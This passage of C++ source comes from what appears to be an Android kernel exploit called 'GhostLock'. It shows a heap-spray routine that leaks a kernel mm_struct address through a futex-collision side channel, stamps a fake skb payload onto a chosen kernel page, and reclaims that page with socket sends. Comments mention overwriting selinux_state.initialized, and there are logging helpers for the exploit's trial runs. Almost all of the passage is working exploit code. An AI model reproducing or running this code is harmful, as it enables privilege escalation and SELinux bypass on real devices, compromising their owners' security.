            kill_child(spray_ctx.childs[i]);
        }
        pr_info("SPRAY:reap_end n=%zu t=%lldus\n",
                pre_ctx.childs.size() + post_ctx.childs.size() +
                        spray_ctx.childs.size(),
                trial_now_us());
        trial_stage("SPRAY:collision_search_begin");
        pr_info("[spray] finding futex collisions... +%lldms\n",
                ms_since(&t_spray));
        {
            struct timespec t_wait;
            clock_gettime(CLOCK_MONOTONIC, &t_wait);
            const pid_t leak_pid = child_leak.get();
            int32_t leak_status = 0;
            pid_t wp = 0;
            long long last_beat = 0;
            int32_t quarter_seen = 0;
            for (;;) {
                wp = waitpid(leak_pid, &leak_status, WNOHANG);
                if (wp == leak_pid) {
                    child_leak.mark_reaped();
                    break;
                }
                if (wp < 0) {
                    pr_warning("waitpid leak child: %m\n");
                    child_leak.mark_reaped();
                    break;
                }
                long long waited = ms_since(&t_wait);
                uint32_t timeout_ms =
                        session::g_exploit_session.profile.execution()
                        ->heap_kernelsnitch_timeout_ms;
                if (static_cast<uint64_t>(waited) >= timeout_ms) {
                    pr_warning("leak child stuck >%ums, killing it\n", timeout_ms);
                    (void) child_leak.terminate_and_wait(SIGKILL);
                    break;
                }
                if (waited - last_beat >= 2000) {
                    size_t scan_done = ks->scan_done;
                    size_t scan_total = ks->total_futexes;
                    if (scan_done > scan_total) scan_done = scan_total;
                    size_t scan_id = (scan_done * 4096) | ((scan_done * 8) % 4096);
                    if (scan_id > static_cast<size_t>FUTEX_SZ) scan_id = static_cast<size_t>FUTEX_SZ;
                    /* pass6.4 R2: quarter milestones so a stalled search is
                     * visible even between the 2s beats. */
                    const size_t pct =
                            scan_total ? scan_done * 100 / scan_total : 0;
                    if (quarter_seen < 4 &&
                        pct >= 25 * static_cast<size_t>(quarter_seen + 1)) {
                        quarter_seen++;
                        pr_info("SPRAY:collision_search_progress pct=%zu "
                                "candidates=%zu/%zu t=%lldus\n",
                                pct, scan_done, scan_total, trial_now_us());
                    }
                    pr_info("[spray]   still finding collisions (%llds) %zu%% "
                            "(futex 0x%zx/0x%zx)...\n",
                            waited / 1000,
                            scan_total ? scan_done * 100 / scan_total : 0,
                            scan_id, (size_t) FUTEX_SZ);
                    last_beat = waited;
                }
                usleep(50000);
            }
            if (wp == leak_pid &&
                (!WIFEXITED(leak_status) || WEXITSTATUS(leak_status) != 0)) {
                pr_warning("leak child exit status=%d\n", leak_status);
            }
        }
        trial_stage("SPRAY:collision_search_end");
        if (!snitch.has_collisions()) {
            pr_warning("[spray] futex collisions not found\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        pr_info("[spray] futex collisions found +%lldms\n",
                ms_since(&t_spray));
        trial_stage("SPRAY:mm_leak_begin");
        (void) snitch.scan();
        pr_info("[spray] mm_struct leaked=0x%zx +%lldms\n",
                snitch.result(), ms_since(&t_spray));
        trial_stage("SPRAY:mm_leak_end");
        uintptr_t leaked = snitch.result();
        /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
        leaked |= static_cast<uintptr_t>(0xf) << 56;
        (session::g_exploit_session.heap.current.last_mm_struct) = leaked;
        /* pass6.2 (owner addendum item 5): spray/reclaim handshake detail -
         * candidate (leaked mm_struct) address, the ORDER3 chunk base the
         * payload is aimed at, and the page believed landed on. A landing miss
         * is inferable from this side by comparing with the dump of the source
         * windows (HEXMAP) taken at deposit time. */
        /* mm_structs live in the direct map */
        if (leaked == static_cast<uintptr_t>(-1) ||
            leaked < kernel::KERNELSNITCH_IDENTITY_START ||
            leaked >= kernel::g_direct_map_end) {
            pr_warning("KernelSnitch mm_struct leak failed\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        uintptr_t base = leaked & ~(kernel::ORDER3_SIZE - 1);
        pr_info("HEAP leak=%016zx base=%016zx send_size=%zu reclaim_sends=%u "
                "believed=%016zx\n",
                (size_t) leaked, (size_t) base, (size_t) kernel::SKB_SEND_SIZE,
                kernel::SKB_RECLAIM_SENDS, (size_t) base);
        /* pass7.3 (DIAGNOSIS18): pre-stamp hot-page gate - the PRIMARY
         * hotness signal. Every earlier gate read the node fields from the
         * LOCAL spray buffer, which payload_builder stamps with its own
         * template word BEFORE any gate runs, so that word can never reflect
         * the kernel page's real content (trials 70/71: constant 0x8c across
         * different kernel addresses; trial 72: SAFE -> fired -> S9 panic on
         * a hot page). This gate judges the node region of the believed page
         * BEFORE prepare_skb_payload() stamps and before CMP_REQUEUE_PI:
         * HOT/READFAIL veto THIS page (return 0 -> prepare_good_kernel_page
         * retries with a fresh spray within the existing
         * heap_prepare_max_attempts ceiling, then fails the attempt cleanly),
         * COLD proceeds to stamp + requeue as today. The post-deposit
         * walk-replay buffer gate (threads.cpp) stays as the second line.
         *
         * DORMANT until a kernel-content reader exists (DIAGNOSIS18 §3):
         * pregate::kPageReaderAvailable is false in this tree, so every page
         * logs verdict=UNVERIFIED action=proceed and the trial-72 behavior is
         * preserved; the eager durable line still records the page/node VA
         * chosen per attempt so panics correlate with page choice meanwhile. */
        {
            const bool pg_tcp_layout = route::route_capability(
                    session::g_exploit_session.profile,
                    [](auto policy) {
                        return std::decay_t<decltype(policy)>::tcp_payload_layout;
                    });
            /* Same geometry prepare_skb_payload() uses for fake_w0:
             * base + payload_delta + W0_OFF (select: SKB_DATA_DELTA=-0xe80,
             * tcp: 0). trial 72: page+0x300 == fake_w0. */
            const uintptr_t pg_node_va =
                    base + static_cast<uintptr_t>(pg_tcp_layout
                                                        ? 0
                                                        : kernel::SKB_DATA_DELTA) +
                    kernel::W0_OFF;
            const race::pregate::Decision pg =
                    race::pregate::evaluate_node_region(
                            pg_node_va,
                            race::pregate::Ranges{kernel::DIRECT_MAP_BASE,
                                                  kernel::g_direct_map_end});
            char pregateline[192];
            if (!pg.verified) {
                (void) snprintf(
                        pregateline, sizeof(pregateline),
                        "PREGATE page=%016zx node=%016zx verdict=UNVERIFIED "
                        "field=- task=- prio=- lock=- action=proceed",
                        (size_t) base, (size_t) pg_node_va);
            } else {
                const race::pregate::Verdict &pv = pg.verdict;
                (void) snprintf(
                        pregateline, sizeof(pregateline),
                        "PREGATE page=%016zx node=%016zx verdict=%s field=%s "
                        "task=%016llx prio=%05u lock=%016llx action=%s",
                        (size_t) base, (size_t) pg_node_va,
                        pv.kind == race::pregate::Kind::Hot
                                ? "HOT"
                                : (pv.kind == race::pregate::Kind::Cold
                                            ? "COLD"
                                            : "READFAIL"),
                        pv.field, (unsigned long long) pv.task, pv.prio,
                        (unsigned long long) pv.lock,
                        pg.veto() ? "skip" : "proceed");
            }
            pr_info("%s\n", pregateline);
            if (pg.veto()) {
                /* Fail-closed skip: same cleanup shape as the other
                 * collision-discovery failure returns above; the retry loop
                 * draws a fresh mm leak (and therefore a fresh page). */
                snitch.reset();
                for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                    kill_child(prepare_ctx.childs[i]);
                }
                cleanup_page_prepare_state();
                return 0;
            }
        }
        trial_stage("SPRAY:payload_build_begin");
        if (!prepare_skb_payload(base, request)) {
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }
        trial_stage("SPRAY:payload_build_end");

        trial_stage("SPRAY:reclaim_setup_begin");
        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));
        session::g_exploit_session.heap.current.state = memory::PayloadPageState::Current;
        int32_t sndbuf = 1 << 20;
        setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        int32_t reclaim_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
        if (reclaim_flags >= 0) {
            fcntl(reclaim_sv[0], F_SETFL, reclaim_flags | O_NONBLOCK);
        }
        std::array<int32_t, 2> pcp_shaping_sv{};
        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv.data()));
        trial_stage("SPRAY:reclaim_setup_end");

        struct iovec iov{};
        iov.iov_base = skb_buf();
        iov.iov_len = kernel::SKB_SEND_SIZE;

        struct msghdr msg{};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;

        /* pass6.2/6.3 R2: sendmsg audit - PCP shaping send; SYSCHK aborts with
         * its own persisted error line on failure. */
        pr_info("SENDMSG enter tag=sendmsg_pcp kind=pcp len=%zu t=%lldus\n",
                (size_t) kernel::SKB_SEND_SIZE, trial_now_us());
        const ssize_t pcp_sent = SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));
        {
            const int saved = errno;
            pr_info("SYSPOST tag=sendmsg_pcp ret=%zd errno=%d t=%lldus\n",
                    pcp_sent, saved, trial_now_us());
            errno = saved;
        }

        /* pass6.4 R2: the release cluster (pin + memfd closes) is the last
         * setup step before the reclaim sends. */
        trial_stage("SPRAY:release_begin");
        (void) kernel::pin_to_core(
            static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            SYSCHK(close(pre_ctx.memfds[i]));
            pre_ctx.memfds[i] = -1;
        }
        for (size_t i = 0; i < post_ctx.childs.size() - 1; i++) {
            SYSCHK(close(post_ctx.memfds[i]));
            post_ctx.memfds[i] = -1;
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i += mm_objs_per_slab) {
            SYSCHK(close(spray_ctx.memfds[i]));
            spray_ctx.memfds[i] = -1;
        }

        SYSCHK(close(pcp_shaping_sv[0]));
        SYSCHK(close(pcp_shaping_sv[1]));
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
        /* Reap the snitch child's memfd: closing it is what drops the
         * mm_struct reference the spray depends on (the previous SYSCHK_pr
         * expansion dropped the close call). */
        const int32_t leak_fd = session::g_exploit_session.heap.leak_memfd.release();
        if (close(leak_fd) != 0) {
            pr_error("SYSCHK(close(memfd_leak)): %m\n");
        }
        session::g_exploit_session.heap.leak_memfd.reset();
        trial_stage("SPRAY:release_end");
        trial_stage("SPRAY:reclaim_sends_begin");
        for (int32_t i = 0; i < kernel::SKB_RECLAIM_SENDS; i++) {
            /* pass6.2/6.3 R2: sendmsg audit - reclaim sends. */
            pr_info("SENDMSG enter tag=sendmsg_reclaim kind=reclaim idx=%d "
                    "len=%zu t=%lldus\n",
                    i, (size_t) kernel::SKB_SEND_SIZE, trial_now_us());
            errno = 0;
            ssize_t sent = sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT);
            {
                const int saved = errno;
                pr_info("SYSPOST tag=sendmsg_reclaim idx=%d ret=%zd errno=%d "
                        "t=%lldus\n",
                        i, sent, saved, trial_now_us());
                errno = saved;
            }
            if (sent <= 0) {
                break;
            }
        }
        pr_info("[spray] payload ready +%lldms\n", ms_since(&t_spray));
        trial_stage("spray_ready");
        snitch.reset();

        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            SYSCHK(close(prepare_ctx.memfds[i]));
            prepare_ctx.memfds[i] = -1;
            kill_child(prepare_ctx.childs[i]);
        }

        return base;
    }

    uintptr_t prepare_good_kernel_page(const memory::WriteRequest &request) {
        trial_stage("prepare_page_begin");
        uint32_t max_attempts = session::g_exploit_session.profile.heap_prepare_max_attempts();
        struct timespec t_good;
        clock_gettime(CLOCK_MONOTONIC, &t_good);
        struct timespec deadline = t_good;
        uint64_t timeout_ns =
                static_cast<uint64_t>(session::g_exploit_session.profile.heap_prepare_timeout_ms()) * 1000000ULL;
        deadline.tv_sec += static_cast<time_t>(timeout_ns / 1000000000ULL);
        deadline.tv_nsec += static_cast<long>(timeout_ns % 1000000000ULL);
        if (deadline.tv_nsec >= 1000000000L) {
            deadline.tv_sec++;
            deadline.tv_nsec -= 1000000000L;
        }
        for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
            uintptr_t base = prepare_kernel_page(&request);
            if (base) {
                memory::PayloadWriteLayout layout = {
                    .parent = (session::g_exploit_session.heap.current.fake_parent),
                    .right = (session::g_exploit_session.heap.current.fake_right),
                    .left = (session::g_exploit_session.heap.current.fake_left),
                    .fops = (session::g_exploit_session.heap.current.fake_fops),
                };
                if (!payload_write_layout_matches_request(&request, &layout)) {
                    pr_warning("payload arm mismatch preserve_child=%d right=%016zx\n",
                               request.preserve_child, layout.right);
                } else if (!payload_write_layout_accepts_page(&request, &layout)) {
                    pr_warning("page %016zx stores an even byte over "
                               "selinux_state.initialized; taking another\n", base);
                } else {
                    pr_info("prepare_kernel_page ok attempt=%u +%lldms\n", attempt,
                            ms_since(&t_good));
                    trial_stage("prepare_page_ok");
                    return base;
                }
            }
            struct timespec now;
            clock_gettime(CLOCK_MONOTONIC, &now);
            if (now.tv_sec > deadline.tv_sec ||
                (now.tv_sec == deadline.tv_sec && now.tv_nsec >= deadline.tv_nsec)) {
                pr_warning("prepare_kernel_page timeout after %u attempts\n", attempt);
                break;
            }
            pr_warning("prepare_kernel_page retry %u/%u +%lldms\n", attempt,
                       max_attempts, ms_since(&t_good));
        }
        return 0;
    }
} // namespace ghostlock::support

namespace ghostlock::support {
    namespace {
        /* pass6.2/6.3: the single trial-log sink instance. gl_log writes it;
         * trial_log_fd() exposes its live fd (the fatal-signal recorder needs
         * the raw descriptor). */
        support::TrialLogSink &trial_log_sink() noexcept {
            static support::TrialLogSink sink;
            return sink;
        }
    } // namespace

    int trial_log_fd() noexcept {
        return trial_log_sink().fd();
    }

    void gl_log(const char *fmt, ...) {
        static int trace_fd = -2;
        va_list ap;
        va_start(ap, fmt);
        vprintf(fmt, ap);
        va_end(ap);
#if defined(__ANDROID__)
        /* pass5 INSTRUMENT: mirror every pr_* line to logcat (tag GhostLock)
         * so the write map, aborts and unwind verdicts survive UI death — the
         * process may hang or be killed right after the line is emitted and
         * stdout/the trace file are then unreachable from the device. */
        va_start(ap, fmt);
        __android_log_vprint(ANDROID_LOG_INFO, "GhostLock", fmt, ap);
        va_end(ap);
#endif
        if (trace_fd == -2) {
            const int raw = open("/data/local/tmp/gl_trace.log",
                                 O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0666);
            trace_fd = raw < 0 ? -1 : fcntl(raw, F_DUPFD_CLOEXEC, 700);
            if (raw >= 0 && trace_fd >= 0) close(raw);
        }
        if (trace_fd >= 0) {
            va_start(ap, fmt);
            vdprintf(trace_fd, fmt, ap);
            va_end(ap);
            fsync(trace_fd);
        }
        /* pass6.2: crash-surviving persistent trial log
         * (/data/local/tmp/ghostlock-app/trial.log - the app's work dir).
         * Every gl_log/pr_* line is mirrored with a monotonic-ms + tid prefix
         * and written as ONE O_SYNC write: durable at write() return, so the
         * last persisted line always localizes the death point of a crashed
         * trial. Truncate/create fresh on the first line of each process
         * (one clean file per trial); 8 MB stop guard (LOG_TRUNCATED). */
        {
            support::TrialLogSink &trial = trial_log_sink();
            static long long start_ms = -1;
            static bool dir_tried = false;            if (!dir_tried) {
                dir_tried = true;
                (void) mkdir("/data/local/tmp/ghostlock-app", 0777);
            }
            if (trial.open("/data/local/tmp/ghostlock-app/trial.log")) {
                char msg[kTrialLogLineMax];
                va_start(ap, fmt);
                const int n = vsnprintf(msg, sizeof(msg), fmt, ap);
                va_end(ap);
                if (n > 0) {
                    struct timespec ts;
                    clock_gettime(CLOCK_MONOTONIC, &ts);
                    const long long now_ms =
                            static_cast<long long>(ts.tv_sec) * 1000LL +
                            static_cast<long long>(ts.tv_nsec / 1000000L);
                    if (start_ms < 0) start_ms = now_ms;
                    const std::size_t mlen =
                            static_cast<std::size_t>(n) < sizeof(msg)
                                ? static_cast<std::size_t>(n)
                                : sizeof(msg) - 1;
                    char line[kTrialLogLineMax];
                    const std::size_t len = trial_log_format(
                        line, sizeof(line), now_ms - start_ms,
                        static_cast<long>(syscall(SYS_gettid)), msg, mlen);
                    trial.write_line(line, len);
                }
            }
        }
    }

    /* pass6.2 structured emitters: ride gl_log, so stdout/logcat/trace/trial
     * all see them and the trial lines are durable per write. */
    void trial_stage(const char *name) {
        pr_info("STAGE:%s t=%lld\n", name ? name : "?", trial_now_us());
    }

    void trial_thread_event(const char *name, const char *event) {
        pr_info("THREAD name=%s event=%s tid=%ld cpu=%d\n",
                name ? name : "?", event ? event : "?",
                static_cast<long>(syscall(SYS_gettid)), sched_getcpu());
    }

    void trial_futex_snap(const char *tag, const void *wait_word,
                          const void *target_word, const void *chain_word) {
        auto read_word = [](const void *p) -> long long {
            return p != nullptr
                       ? static_cast<long long>(__atomic_load_n(
                             static_cast<const uint32_t *>(p),
                             __ATOMIC_RELAXED))
                       : -1;
        };
        pr_info("FUTEXSNAP tag=%s wait=%lld target=%lld chain=%lld\n",
                tag ? tag : "?", read_word(wait_word), read_word(target_word),
                read_word(chain_word));
    }

    void trial_hexmap(const char *tag, std::size_t base_off, const void *buf,
                      std::size_t len) {
        if (buf == nullptr) return;
        const auto *p = static_cast<const unsigned char *>(buf);
        char hex[65];
        for (std::size_t off = 0; off < len; off += 32) {
            std::size_t chunk = len - off;
            if (chunk > 32) chunk = 32;
            for (std::size_t i = 0; i < chunk; i++) {
                static constexpr char digits[] = "0123456789abcdef";
                hex[i * 2] = digits[p[off + i] >> 4];
                hex[i * 2 + 1] = digits[p[off + i] & 0xf];
            }
            hex[chunk * 2] = 0;
            pr_info("HEXMAP tag=%s off=%06zx %s\n", tag ? tag : "?",
                    base_off + off, hex);
        }
    }
} // namespace ghostlock::support
